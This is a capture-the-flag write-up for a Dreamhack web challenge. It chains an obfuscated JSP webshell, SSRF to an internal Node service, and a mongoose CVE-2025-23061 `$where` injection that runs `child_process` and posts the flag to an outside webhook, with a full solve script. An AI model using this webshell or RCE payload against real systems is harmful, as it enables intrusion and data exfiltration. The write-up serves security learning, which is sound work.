## Fruit Market  

<img src="images/chall.png" width=600>

This challenge involves a publicly accessible Spring webapp on port `8001` and an internal Node service.  

The Spring webapp handles user accounts and provides the frontend interface for users, while the Node service uses MongoDB to store fruit and nutrition data.  

```yaml
services:
  nginx:
    image: nginx:1.27-alpine
    container_name: nginx
    ports:
      - "8001:8001"
    depends_on:
      - market-app
      - resource
    volumes:
      - ./deploy/nginx/nginx.conf:/etc/nginx/nginx.conf:ro

  market-app:
    build: ./deploy/app
    container_name: market-app
    environment:
      - SPRING_PROFILES_ACTIVE=prod
    depends_on:
      - redis

  resource:
    build: ./deploy/resource
    container_name: resource
    environment:
      - MONGO_URI=mongodb://mongo:27017/fruitdb
    depends_on:
      - mongo

  mongo:
    image: mongo:4.4
    container_name: mongo

  redis:
    image: redis:7-alpine
    ports: 
      - "6379:6379"
```

The Node service is our main priority since it contains the `/flag` binary in root, hinting that we need to SSRF to it from the public Spring container somehow.  

```dockerfile
FROM node:22-slim

ENV USER dreamhack
ENV PORT 3000

RUN adduser --disabled-password -u 1337 $USER

WORKDIR /app
COPY . .

RUN apt-get update && \
    apt-get install -y gcc curl && \
    rm -rf /var/lib/apt/lists/*

RUN gcc -o /flag flag.c && \
    rm flag.c && \
    chmod 4111 /flag

RUN mv ./flag.txt /flag.txt && \
    chmod 400 /flag.txt
    
RUN npm install --production

EXPOSE $PORT
USER $USER
CMD ["node", "server.js"]
```

In the Spring container source, we will actually find a `shell.jsp` bundled into the Spring application source in `/deploy/app/fms/src/main/webapp/uploads`.  

Although it is slightly obfuscated, it is essentially a JSP webshell that takes in a `cmd` URL parameter to execute.  

```jsp
<%@ page import="java.util.*,java.io.*"%>
<%
    Class rt = Class.forName(new String(new byte[] { 106, 97, 118, 97, 46, 108, 97, 110, 103, 46, 82, 117, 110, 116, 105, 109, 101 }));
    Process e = (Process) rt.getMethod(new String(new byte[] { 101, 120, 101, 99 }), String.class).invoke(rt.getMethod(new String(new byte[] { 103, 101, 116, 82, 117, 110, 116, 105, 109, 101 })).invoke(null, new Object[]{}),  new Object[] { request.getParameter("cmd") });
    java.io.InputStream in = e.getInputStream();
    int a = -1;
    byte[] b = new byte[2048];
    out.print("<pre>");
    while((a=in.read(b))!=-1){
        out.println(new String(b));
    }
    out.print("</pre>");
%>
```

Since uploaded files are accessible through the `/uploads` endpoint, we just have to login and visit `/uploads/shell.jsp?cmd=`, then execute a `curl` to SSRF into the Node container.  

```bash
curl http://resource:3000
```

Inspecting the Node service, we will realise that `/flag` is not referenced anywhere in the source, hinting that we need to get RCE somehow to execute it.  

Looking at `package.json`, we will realise that the Node container actually installs `mongoose@8.9.4`, which has [CVE-2025-23061](cve-2025-23061) that grants RCE through attacker-controlled `populate()` options.  

Furthermore, `express@4.19.2` is installed, and this version uses `qs` to parse query parameters, allowing us to pass in objects through URL parameters. This will come in handy later.  

```json
{
  "name": "fruit-resource",
  "version": "1.0.0",
  "main": "index.js",
  "type": "module",
  "scripts": {
    "test": "echo \"Error: no test specified\" && exit 1"
  },
  "keywords": [],
  "author": "",
  "license": "ISC",
  "description": "",
  "dependencies": {
    "cors": "^2.8.5",
    "express": "^4.19.2",
    "mongoose": "8.9.4",
    "morgan": "^1.10.1"
  }
}
```

`/_resource/test` provides the exact RCE sink we need. It takes in an Express-parsed `view` URL parameter, which it then passes as options into a `populate()` call.  

```js
r.get("/_resource/test", async (req, res) => {
  const v = req.query.view || "nutritionProfile";
  const f = await Fruit.find().populate(v).lean();
  if (!f) return res.sendStatus(404);
  res.json(f);
});
```

We can follow [this writeup](https://www.opswat.com/blog/technical-discovery-mongoose-cve-2025-23061-cve-2024-53900) to craft the payload, leveraging Express `qs` to craft the options object we need. Since `mongoose` is running in Node.js 22 in this setup, we need to use `process.getBuiltinModule()` instead to access the `child_process` module.  

Once we attain RCE, we just have to exfiltrate the flag to our webhook.  

```python
payload = {
    'view[path]': 'nutritionProfile',
    "view[match][0][$or][0][$where]": 'typeof global != "undefined" ? global.process.getBuiltinModule("child_process").execSync("/flag | curl -X POST -d @- <webhook>") : 1'
}

cmd = f"curl http://resource:3000/api/_resource/test?{urlencode(payload)}"
```

Using `shell.jsp` from earlier, we can then SSRF to `/_resource/test` with our payload to trigger the RCE.  

Below is my full solve script for this challenge.  

```python
import requests
from urllib.parse import urlencode

url = 'http://host3.dreamhack.games:17651/'
s = requests.Session()

creds = {
    'userId': 'hacked',
    'password': 'hacked',
    'nickname': 'hacked',
    'phone': '123'
}

# login
res = s.post(f"{url}/register", data=creds)
res = s.post(f'{url}/login', data=creds)

assert 'hello' in res.text.lower()
print("> Logged in")

# mongoose rce cve
webhook = 'https://uxxpevn.request.dreamhack.games'

rce = 'typeof global != "undefined" ? global.process.getBuiltinModule("child_process").execSync("/flag | curl -X POST -d @- %s") : 1' % webhook

payload = {
    'view[path]': 'nutritionProfile',
    "view[match][0][$or][0][$where]": rce
}

cmd = f"curl http://resource:3000/api/_resource/test?{urlencode(payload)}"

res = s.get(f"{url}/uploads/shell.jsp", params={
    "cmd": cmd
})

print("> Sent payload")
```

Flag: `DH{XXE_to_55RF_t0_RCE:0AaRcihYnA5c0nX3DfKGXw==}`